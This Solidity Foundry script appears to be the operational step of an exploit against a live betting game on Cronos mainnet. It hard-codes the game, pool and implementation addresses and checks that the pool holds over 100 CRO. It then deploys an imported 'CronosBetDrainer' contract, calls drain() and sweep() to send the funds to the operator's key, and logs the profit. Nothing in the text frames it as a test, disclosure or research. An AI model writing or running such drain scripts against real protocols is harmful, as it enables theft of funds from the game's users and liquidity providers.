// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {CronosBetDrainer} from "../src/CronosBetDrainer.sol";

contract CronosBetDrainScript is Script {
    address constant P1 = 0x1C5759dAc17e8ebac77a43dBBBF1D5BeF476B78b;
    address constant GAME = 0xFde47E023BfB76C2cdE4e732Cab4466743C86b5e;
    address constant PAIR = 0xbf62c67eA509E86F07c8c69d0286C0636C50270b;
    address constant IMPL = 0x99dd52B2110FC799886C4273ffcC4bA8A7380629;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        require(block.chainid == 25, "chain != cronos 25");
        require(P1.code.length == 170, "P1 proxy code changed");
        require(GAME.code.length == 8114, "game code size changed");
        require(IMPL.code.length == 14405, "impl code size changed");
        (uint256 mn, uint256 mx, uint256 edge, uint256 en) = IGame(GAME).getGameConfig();
        require(mn == 0.01 ether && mx == 1 ether && edge == 500 && en == 1, "game config changed");
        require(P1.balance > 100 ether, "pool balance changed/drained");
        require(owner.balance > 0, "owner has no CRO for gas");
        vm.startBroadcast(pk);
        CronosBetDrainer d = new CronosBetDrainer();
        d.drain();
        uint256 profit = address(d).balance;
        d.sweep();
        vm.stopBroadcast();
        console2.log("DRAINER", address(d));
        console2.log("PROFIT_BEFORE_GAS_WEI", profit);
        console2.log("OWNER", owner);
    }
}
interface IGame {
    function getGameConfig() external view returns (uint256, uint256, uint256, uint256);
}
